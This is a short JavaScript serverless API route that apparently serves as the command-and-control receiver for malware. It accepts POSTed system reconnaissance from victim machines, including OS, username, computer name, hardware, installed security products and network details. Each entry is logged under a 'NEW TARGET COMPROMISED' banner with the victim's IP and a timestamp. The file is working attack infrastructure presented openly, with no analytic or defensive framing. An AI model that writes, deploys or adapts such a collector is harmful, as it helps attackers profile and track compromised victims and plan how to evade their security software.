export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  try {
    const clientIP = req.headers['x-forwarded-for'] || req.connection.remoteAddress;
    const userAgent = req.headers['user-agent'];
    const timestamp = new Date().toISOString();
    
    const { data } = req.body;
    let systemData;

    try {
      systemData = JSON.parse(data);
    } catch (e) {
      systemData = data;
    }

    console.log('🎯 NEW TARGET COMPROMISED:');
    console.log('────────────────────────────');
    console.log('⏰ Time:', timestamp);
    console.log('🌐 IP:', clientIP);
    console.log('🖥️  OS:', systemData?.OS || 'Unknown');
    console.log('👤 User:', systemData?.UserName || 'Unknown');
    console.log('💻 Computer:', systemData?.ComputerName || 'Unknown');
    console.log('🔧 CPU:', systemData?.CPU || 'Unknown');
    console.log('💾 RAM:', systemData?.RAM_GB || 'Unknown', 'GB');
    console.log('🛡️  Security:', systemData?.SecurityProducts || 'None');
    console.log('📡 Network:', systemData?.NetworkInfo || 'Unknown');
    console.log('────────────────────────────');

    res.status(200).json({ 
      status: 'success',
      message: 'Data received'
    });

  } catch (error) {
    console.error('Error:', error);
    res.status(500).json({ error: 'Internal error' });
  }
}
